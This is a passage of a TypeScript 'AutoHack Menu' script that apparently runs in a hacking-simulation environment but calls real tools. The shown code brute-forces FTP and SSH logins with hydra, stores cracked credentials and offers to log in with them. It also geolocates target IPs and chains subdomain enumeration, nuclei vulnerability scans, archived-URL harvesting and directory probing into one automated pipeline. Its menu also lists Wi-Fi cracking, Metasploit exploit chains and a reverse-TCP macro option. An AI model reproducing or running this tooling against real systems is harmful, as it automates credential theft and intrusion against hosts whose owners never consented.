    println(`  1) UserEnum results (${enumUsers.join(", ")})`);
    println(`  2) Default list     (${defaultUsers.join(", ")})`);
    const srcPick = (await prompt("Pick 1-2 [1]: "))?.trim();
    if (srcPick === "2") users = defaultUsers; else users = enumUsers;
  } else if (enumUsers.length) {
    users = enumUsers;
  } else {
    users = defaultUsers;
    println({ text: `[!] UserEnum returned none — using defaults`, color: "yellow" });
  }
  println(`[+] Users: ${users.join(", ")}`);

  log.push(`## Users tried`, ...users.map((u) => `- ${u}`), "");
  await FileSystem.WriteFile(outFile, log.join("\n"));

  const foundCreds: Array<{ user: string; pass: string }> = [];
  for (let i = 0; i < users.length; i++) {
    const u = users[i];
    println({ text: `\n[hydra ${i + 1}/${users.length}] user=${u}`, color: "cyan" });
    const hydraOut = await sh(`hydra -T ${ip}:${port} -P ${WORDLIST} -l ${u}`);
    const summaryLines = hydraOut.split(/\r?\n/)
      .filter((l) =>
        /Login information matched|USER|PASSWORD|^\|/.test(l) ||
        /matched|failed|Could not connect/i.test(l)
      ).join("\n");
    println(summaryLines || "(no hydra output)");

    const creds = parseHydraCreds(hydraOut);
    if (creds.length) {
      for (const c of creds) {
        foundCreds.push(c);
        println({ text: `  ✅ ${c.user} / ${c.pass}`, color: "green" });
        log.push(`- ${c.user} : ${c.pass}`);
      }
    } else {
      println({ text: `  ❌ no match for ${u}`, color: "red" });
    }
    await FileSystem.WriteFile(outFile, log.join("\n"));
  }

  newLine();
  println("=".repeat(50));
  const intel = await loadIntel();
  mergeUnique(intel.ips, [ip]);
  if (foundCreds.length) {
    mergeCreds(
      intel.creds,
      foundCreds.map((c) => ({ user: c.user, pass: c.pass, service: protocol }))
    );
  }
  await saveIntel(intel);

  if (!foundCreds.length) {
    println({ text: "[!] No credentials recovered.", color: "red" });
    println({ text: `    Saved log: ${outFile}`, color: "yellow" });
    return;
  }

  println({ text: `[+] Credentials found:`, color: "green" });
  printTable(foundCreds.map((c) => ({ User: c.user, Password: c.pass })));

  const cred = foundCreds[0];
  const connectCmd =
    protocol === "ssh"
      ? `ssh -h ${cred.user}@${ip} -p ${port}`
      : `ftp -h ${ip} -u ${cred.user} -p ${cred.pass}`;

  println({ text: `Connection command:`, color: "cyan" });
  println({ text: `  ${connectCmd}`, color: "yellow" });

  const yn = await prompt({ label: "\nRun connection now? (y/N): " });
  if (yn?.toLowerCase().startsWith("y")) {
    println(`\n[*] ${connectCmd}`);
    const out = await sh(connectCmd);
    println(out || "(interactive session — type commands manually)");
  }
  println({ text: `\n[+] Merged to out/intel.json`, color: "green" });
}

// =====================================================================
// 9) Dirhunter + curl
// =====================================================================

function parseDirhunterPaths(out: string): string[] {
  const paths = new Set<string>();
  for (const rawLine of out.split(/\r?\n/)) {
    const line = rawLine.trim();
    if (!line) continue;
    const urlM = line.match(/https?:\/\/[^\s]+/);
    if (urlM) {
      try { const u = new URL(urlM[0]); paths.add(u.pathname + u.search); continue; } catch {}
    }
    const slashM = line.match(/^\s*(\/\S+)(?:\s+\[?\d{3}\]?)?/);
    if (slashM) { paths.add(slashM[1]); continue; }
    const foundM = line.match(/(?:Found|FOUND|found|PATH|Path)[:\s]+(\/\S+)/);
    if (foundM) { paths.add(foundM[1]); continue; }
    const codeFirstM = line.match(/^\s*\[?\d{3}\]?\s+(\/\S+)/);
    if (codeFirstM) paths.add(codeFirstM[1]);
  }
  return Array.from(paths).sort();
}

async function dirhunterCurl() {
  await Shell.clear();
  println({ text: "=== Dirhunter + Curl ===", color: "green" });
  newLine();

  const domain = (await prompt("Domain (e.g. example.com): "))?.trim();
  if (!domain) { println({ text: "No domain given.", color: "red" }); return; }

  println(`\n[*] dirhunter ${domain}…`);
  const dirOut = await sh(`dirhunter ${domain}`);
  println(dirOut || "(no output)");

  const paths = parseDirhunterPaths(dirOut);
  if (!paths.length) {
    println({ text: "\n[!] No paths found.", color: "yellow" });
    const candidates = dirOut.split(/\r?\n/).map((l) => l.trim())
      .filter((l) => l.includes("/") && l.length > 1);
    if (candidates.length) {
      println({ text: "Lines containing '/':", color: "cyan" });
      candidates.forEach((c) => println(`  ${c}`));
    }
    return;
  }

  println({ text: `\n[+] Found ${paths.length} path(s):`, color: "green" });
  paths.forEach((p) => println(`  ${p}`));

  const report: string[] = [`# Dirhunter + Curl — ${domain}`, `# Paths found: ${paths.length}`, ""];
  const intel = await loadIntel();
  mergeUnique(intel.domains, [domain]);
  mergeUnique(intel.urls, paths.map((p) => `http://${domain}${p}`));

  for (let i = 0; i < paths.length; i++) {
    const p = paths[i];
    const url = `http://${domain}${p}`;
    println({ text: `\n[${i + 1}/${paths.length}] curl ${url}`, color: "cyan" });
    const out = await sh(`curl ${url}`);
    if (out && out.trim()) {
      println(out);
      report.push(`## ${p}`, `GET ${url}`, "```", out.trim().slice(0, 4000), "```", "");
    } else {
      println("(empty response)");
      report.push(`## ${p}`, "(empty response)", "");
    }
  }
//made by XxGeodudexX
  const safe = domain.replace(/[^a-z0-9.-]/gi, "_");
  await FileSystem.WriteFile(`out/dirhunter-curl-${safe}.md`, report.join("\n"));
  await saveIntel(intel);
  println({ text: `\n[+] Saved report + merged to out/intel.json`, color: "green" });
}

// =====================================================================
// 10) GeoIP + WigleNet
// =====================================================================

interface SubnetRow {
  type: string; ip: string; longitude: string; latitude: string;
  city: string; country: string;
}

function parseWigle(out: string): SubnetRow[] {
  const rows: SubnetRow[] = [];
  for (const line of out.split(/\r?\n/)) {
    const m = line.match(
      /^\|\s*([^|]+?)\s*\|\s*(\d+\.\d+\.\d+\.\d+)\s*\|\s*([^|]+?)\s*\|\s*([^|]+?)\s*\|\s*([^|]+?)\s*\|\s*([^|]+?)\s*\|$/
    );
    if (!m) continue;
    const type = m[1].trim();
    if (/^type$/i.test(type) || /^-+$/.test(type)) continue;
    rows.push({
      type, ip: m[2].trim(), longitude: m[3].trim(), latitude: m[4].trim(),
      city: m[5].trim(), country: m[6].trim(),
    });
  }
  return rows;
}

async function geoWigle() {
  await Shell.clear();
  println({ text: "=== GeoIP + WigleNet ===", color: "green" });
  newLine();

  const ip = (await prompt("Target IP: "))?.trim();
  if (!ip) return;
  if (!isValidIp(ip) || !(await Networking.IsIp(ip))) {
    println({ text: `Invalid IP: ${ip}`, color: "red" }); return;
  }

  println(`\n[*] geoip ${ip}…`);
  const geoOut = await sh(`geoip ${ip}`);
  println(geoOut || "(no output)");

  const latM = geoOut.match(/Latitude:\s*([-\d.]+)/i);
  const lonM = geoOut.match(/Longitude:\s*([-\d.]+)/i);
  const countryM = geoOut.match(/Country:\s*(.+)/i);
  const cityM = geoOut.match(/City:\s*(.+)/i);

  if (!latM || !lonM) {
    println({ text: "[!] Could not parse Latitude / Longitude.", color: "red" }); return;
  }
  const lat = latM[1].trim();
  const lon = lonM[1].trim();
  println({ text: `[+] Lat: ${lat}  Lon: ${lon}`, color: "green" });

  println(`\n[*] python3 wiglenet.py -lat ${lat} -long ${lon}…`);
  const wigleOut = await sh(`python3 wiglenet.py -lat ${lat} -long ${lon}`);
  println(wigleOut || "(no output)");

  const subnets = parseWigle(wigleOut);
  if (!subnets.length) {
    println({ text: "[!] No subnets parsed.", color: "yellow" });
  } else {
    newLine();
    println({ text: `[+] Found ${subnets.length} subnet(s):`, color: "yellow" });
    printTable(
      subnets.map((s) => ({
        Type: s.type, IP: s.ip, City: s.city, Country: s.country,
      }))
    );
  }

  const report: string[] = [
    `# GeoIP + WigleNet — ${ip}`,
    `Country: ${countryM?.[1]?.trim() ?? "?"}`,
    `City: ${cityM?.[1]?.trim() ?? "?"}`,
    `Latitude: ${lat}`, `Longitude: ${lon}`, "",
    "## geoip raw", geoOut.trim(), "",
    "## wiglenet raw", wigleOut.trim(), "",
    "## Discovered subnets",
    ...subnets.map((s) => `${s.type} ${s.ip} (${s.city}, ${s.country})`),
  ];
  const safe = ip.replace(/[^0-9.]/g, "_");
  await FileSystem.WriteFile(`out/geo-${safe}.txt`, report.join("\n"));

  const intel = await loadIntel();
  mergeUnique(intel.ips, [ip]);
  mergeUnique(intel.ips, subnets.map((s) => s.ip));
  await saveIntel(intel);
  println({ text: `\n[+] Saved out/geo-${safe}.txt + merged to intel`, color: "green" });
}

// =====================================================================
// 11) subfinder
// =====================================================================

async function subfinderTool() {
  await Shell.clear();
  println({ text: "=== subfinder ===", color: "green" });
  newLine();

  const domain = (await prompt("Domain: "))?.trim();
  if (!domain) { println({ text: "No domain given.", color: "red" }); return; }

  println(`\n[*] subfinder -d ${domain} -o out/subs.txt…`);
  const out = await sh(`subfinder -d ${domain} -o out/subs.txt`);
  println(out || "(no output)");

  // Prefer reading the file; fall back to parsing stdout
  let subsRaw = "";
  try { subsRaw = await FileSystem.ReadFile("out/subs.txt"); } catch {}
  if (!subsRaw.trim()) subsRaw = out;

  const subs = subsRaw
    .split(/\r?\n/)
    .map((s) => s.trim())
    .filter((s) => s && !s.startsWith("#") && s.includes("."));

  println({ text: `[+] ${subs.length} subdomain(s)`, color: "green" });
  subs.forEach((s) => println(`  ${s}`));

  const intel = await loadIntel();
  mergeUnique(intel.domains, [domain]);
  mergeUnique(intel.subdomains, subs);
  await saveIntel(intel);
  println({ text: `[+] Merged to out/intel.json`, color: "green" });
}

// =====================================================================
// 12) nuclei (on subdomains / host file)
// =====================================================================

async function nucleiTool() {
  await Shell.clear();
  println({ text: "=== nuclei ===", color: "green" });
  newLine();

  const intel = await loadIntel();
  let hostsFile = "";

  // Offer to use existing subfinder output if present
  const subsExist = await (async () => {
    try { await FileSystem.ReadFile("out/subs.txt"); return true; }
    catch { return false; }
  })();

  if (subsExist) {
    const yn = await prompt({
      label: "Use out/subs.txt from subfinder? (Y/n): ",
    });
    if (!yn || yn.toLowerCase().startsWith("y") || yn.trim() === "") {
      hostsFile = "out/subs.txt";
    }
  }

  if (!hostsFile) {
    const manual = (await prompt("Hosts file path: "))?.trim();
    if (manual) {
      hostsFile = manual;
    } else {
      // Build from intel (subdomains + domains), or prompt for single target
      const combined = [...intel.subdomains, ...intel.domains];
      if (combined.length) {
        const yn = await prompt({
          label: `Use ${combined.length} host(s) from intel? (Y/n): `,
        });
        if (!yn || yn.toLowerCase().startsWith("y") || yn.trim() === "") {
          await FileSystem.WriteFile("out/nuclei-hosts.txt", combined.join("\n"));
          hostsFile = "out/nuclei-hosts.txt";
        }
      }
      if (!hostsFile) {
        const single = (await prompt("Single host/URL: "))?.trim();
        if (!single) { println({ text: "Aborted.", color: "yellow" }); return; }
        await FileSystem.WriteFile("out/nuclei-hosts.txt", single);
        hostsFile = "out/nuclei-hosts.txt";
      }
    }
  }

  println(`\n[*] nuclei -h ${hostsFile}…`);
  const out = await sh(`nuclei -h ${hostsFile}`);
  println(out || "(no output)");

  // Extract findings into intel.notes
  let findings = 0;
  for (const line of out.split(/\r?\n/)) {
    const t = line.trim();
    if (!t) continue;
    if (/sqli|sql injection|xss|rce|lfi|ssrf|vuln|\[high\]|\[critical\]|\[medium\]/i.test(t)) {
      intel.notes.push(`nuclei: ${t}`);
      findings++;
    }
  }
  await saveIntel(intel);

  println({
    text: `[+] ${findings} finding(s) merged to out/intel.json (Notes)`,
    color: "green",
  });
}

// =====================================================================
// 13) waybackurls
// =====================================================================

async function waybackUrlsTool() {
  await Shell.clear();
  println({ text: "=== waybackurls ===", color: "green" });
  newLine();

  const domain = (await prompt("Domain: "))?.trim();
  if (!domain) { println({ text: "No domain given.", color: "red" }); return; }

  println(`\n[*] waybackurls ${domain}…`);
  // waybackurls reads from stdin; fall back to passing as arg if unsupported
  let out = await sh(`echo "${domain}" | waybackurls`);
  if (!out || !out.trim()) {
    out = await sh(`waybackurls ${domain}`);
  }
  if (!out || !out.trim()) {
    println({ text: "[!] waybackurls returned nothing.", color: "yellow" });
    return;
  }

  const urls = out
    .split(/\r?\n/)
    .map((u) => u.trim())
    .filter((u) => u && /^https?:\/\//i.test(u));

  println({ text: `[+] ${urls.length} URL(s)`, color: "green" });
  urls.slice(0, 30).forEach((u) => println(`  ${u}`));
  if (urls.length > 30) println(`  … and ${urls.length - 30} more`);

  const intel = await loadIntel();
  mergeUnique(intel.domains, [domain]);
  mergeUnique(intel.urls, urls);
  await saveIntel(intel);

  await FileSystem.WriteFile(`out/waybackurls-${domain.replace(/[^a-z0-9.-]/gi, "_")}.txt`, urls.join("\n"));
  println({ text: `[+] Saved + merged to out/intel.json`, color: "green" });
}

// =====================================================================
// 14) mxlookup
// =====================================================================

async function mxLookupTool() {
  await Shell.clear();
  println({ text: "=== mxlookup ===", color: "green" });
  newLine();

  const domain = (await prompt("Domain: "))?.trim();
  if (!domain) { println({ text: "No domain given.", color: "red" }); return; }

  println(`\n[*] mxlookup ${domain}…`);
  const out = await sh(`mxlookup ${domain}`);
  println(out || "(no output)");

  // Extract hostnames (typically mail.<domain>) and IPs
  const hosts: string[] = [];
  const ips: string[] = [];
  for (const m of out.matchAll(/\b(\d+\.\d+\.\d+\.\d+)\b/g)) ips.push(m[1]);
  for (const m of out.matchAll(/(?:MX|mail exchanger|preference)[^\n]*?([a-z0-9-]+(?:\.[a-z0-9-]+)+)/gi)) {
    hosts.push(m[1].toLowerCase());
  }
  // Also grab lines that look like "10 mail.foo.com."
  for (const line of out.split(/\r?\n/)) {
    const m = line.match(/^\s*\d+\s+([a-z0-9-]+(?:\.[a-z0-9-]+)+)\.?/i);
    if (m) hosts.push(m[1].toLowerCase());
  }

  const uniqHosts = Array.from(new Set(hosts));
  const uniqIps = Array.from(new Set(ips));

  if (uniqHosts.length) {
    println({ text: `[+] MX host(s):`, color: "green" });
    uniqHosts.forEach((h) => println(`  ${h}`));
  }
  if (uniqIps.length) {
    println({ text: `[+] IP(s):`, color: "green" });
    uniqIps.forEach((i) => println(`  ${i}`));
  }

  const intel = await loadIntel();
  mergeUnique(intel.domains, [domain]);
  mergeUnique(intel.subdomains, uniqHosts);
  mergeUnique(intel.ips, uniqIps);
  await saveIntel(intel);
  println({ text: `[+] Merged to out/intel.json`, color: "green" });
}

// =====================================================================
// 0) Full Auto Chain — domain pipeline
// =====================================================================

async function fullAutoChain() {
  await Shell.clear();
  println({ text: "=== Full Auto Chain ===", color: "green" });
  newLine();
  println("domain → subfinder → nuclei → waybackurls → mxlookup → nslookup/whois → dirhunter");
  newLine();

  const domain = (await prompt("Root domain: "))?.trim();
  if (!domain) { println({ text: "No domain given.", color: "red" }); return; }

  const intel = await loadIntel();
  mergeUnique(intel.domains, [domain]);
//made by XxGeodudexX
  // 1. subfinder
  println("\n[1/6] subfinder…");
  const sfOut = await sh(`subfinder -d ${domain} -o out/subs.txt`);
  let subsRaw = "";
  try { subsRaw = await FileSystem.ReadFile("out/subs.txt"); } catch {}
  if (!subsRaw.trim()) subsRaw = sfOut;
  const subs = subsRaw.split(/\r?\n/).map((s) => s.trim())
    .filter((s) => s && s.includes(".") && !s.startsWith("#"));
  mergeUnique(intel.subdomains, subs);
  println(`  → ${subs.length} subdomain(s)`);

  // 2. nuclei on subdomains (or root domain if none)
  const hostsForNuclei = subs.length ? subs : [domain];
  await FileSystem.WriteFile("out/nuclei-hosts.txt", hostsForNuclei.join("\n"));
  println("\n[2/6] nuclei -h out/nuclei-hosts.txt…");
  const nucOut = await sh(`nuclei -h out/nuclei-hosts.txt`);
  let findings = 0;
  for (const line of nucOut.split(/\r?\n/)) {
    const t = line.trim();
    if (!t) continue;
    if (/sqli|sql injection|xss|rce|lfi|ssrf|vuln|\[high\]|\[critical\]|\[medium\]/i.test(t)) {
      intel.notes.push(`nuclei(${domain}): ${t}`);
      findings++;
    }
  }
  println(`  → ${findings} finding(s)`);

  // 3. waybackurls
  println("\n[3/6] waybackurls…");
  let wbOut = await sh(`echo "${domain}" | waybackurls`);
  if (!wbOut || !wbOut.trim()) wbOut = await sh(`waybackurls ${domain}`);
  const wbUrls = wbOut.split(/\r?\n/).map((u) => u.trim())
    .filter((u) => u && /^https?:\/\//i.test(u));
  mergeUnique(intel.urls, wbUrls);
  println(`  → ${wbUrls.length} URL(s)`);
  await FileSystem.WriteFile(`out/waybackurls-${domain.replace(/[^a-z0-9.-]/gi, "_")}.txt`, wbUrls.join("\n"));

  // 4. mxlookup
  println("\n[4/6] mxlookup…");
  const mxOut = await sh(`mxlookup ${domain}`);
  const mxHosts: string[] = [];
  const mxIps: string[] = [];
  for (const m of mxOut.matchAll(/\b(\d+\.\d+\.\d+\.\d+)\b/g)) mxIps.push(m[1]);
  for (const line of mxOut.split(/\r?\n/)) {
    const m = line.match(/^\s*\d+\s+([a-z0-9-]+(?:\.[a-z0-9-]+)+)\.?/i);
    if (m) mxHosts.push(m[1].toLowerCase());
  }
  mergeUnique(intel.subdomains, Array.from(new Set(mxHosts)));
  mergeUnique(intel.ips, Array.from(new Set(mxIps)));
  println(`  → ${mxHosts.length} MX host(s), ${mxIps.length} IP(s)`);

  // 5. nslookup + whois
  println("\n[5/6] nslookup + whois…");
  const dns = await sh(`nslookup ${domain}`);
  const who = await sh(`whois ${domain}`);
  for (const m of dns.matchAll(/Address:\s*(\d+\.\d+\.\d+\.\d+)/gi)) {
    intel.ips.push(m[1]);
  }
  for (const m of who.matchAll(/[\w.+-]+@[\w.-]+\.\w+/g)) {
    mergeUnique(intel.emails, [m[0]]);
  }
  console.log; // no-op

  // 6. dirhunter
  println("\n[6/6] dirhunter…");
  const dhOut = await sh(`dirhunter ${domain}`);
  const paths = parseDirhunterPaths(dhOut);
  mergeUnique(intel.urls, paths.map((p) => `http://${domain}${p}`));
  println(`  → ${paths.length} path(s)`);

  // Dedupe ips just in case
  intel.ips = Array.from(new Set(intel.ips));

  await saveIntel(intel);

  newLine();
  println({ text: "=== Chain Complete ===", color: "green" });
  println(`Domains    : ${intel.domains.length}`);
  println(`Subdomains : ${intel.subdomains.length}`);
  println(`IPs        : ${intel.ips.length}`);
  println(`URLs       : ${intel.urls.length}`);
  println(`Emails     : ${intel.emails.length}`);
  println(`Notes      : ${intel.notes.length}`);
  newLine();
  println({ text: `Full intel: out/intel.json  /  out/intel.md`, color: "green" });
}

// =====================================================================
// Menu
// =====================================================================

async function main() {
  await Shell.clear();
  println({ text: "=== AutoHack Menu (v2) ===", color: "green" });
  newLine();

  println("   0) ⚡ Full Auto Chain (domain → subfinder → nuclei → wayback → mxlookup → dirhunter)");
  println("   1) Wi-Fi hack (Networking.Wifi + hashcat)");
  println("   2) Network scan + nmap + net_tree");
  println("   3) Domain recon (nslookup/whois/lynx/dirhunter)");
  println("   4) Name OSINT (lynx parser)");
  println("   5) Exploit chain (recon → msfconsole commands)");
  println("   6) Reverse TCP (office_word_macro plan)");
  println("   7) John batch cracker (pw dec.txt)");
  println("   8) Hydra → FTP/SSH chain");
  println("   9) Dirhunter + curl");
  println("  10) GeoIP + WigleNet");
  println("  11) subfinder (subdomain enumeration)");
  println("  12) nuclei (vuln scan)");
  println("  13) waybackurls (historical URLs)");
  println("  14) mxlookup (MX records)");
  println("  15) 📋 View Intel Summary");
  newLine();

  const choice = (await prompt("Pick 0-15: "))?.trim();

  switch (choice) {
    case "0":  await fullAutoChain(); break;
    case "1":  await wifiHack(); break;
    case "2":  await networkScan(); break;
    case "3":  await domainRecon(); break;
    case "4":  await nameOsint(); break;
    case "5":  await exploitChain(); break;
    case "6":  await reverseTcp(); break;
    case "7":  await johnBatch(); break;
    case "8":  await hydraFtpSsh(); break;
    case "9":  await dirhunterCurl(); break;
    case "10": await geoWigle(); break;
    case "11": await subfinderTool(); break;
    case "12": await nucleiTool(); break;
    case "13": await waybackUrlsTool(); break;
    case "14": await mxLookupTool(); break;
    case "15": await showIntel(); break;
    default:
      println({ text: `Invalid choice: ${choice}`, color: "red" });
  }
}

main();

//made by XxGeodudexX
// You cna contact me via Discord, Steam or mail
//quantumgatetechnologies@gmail.com
//Enjoy
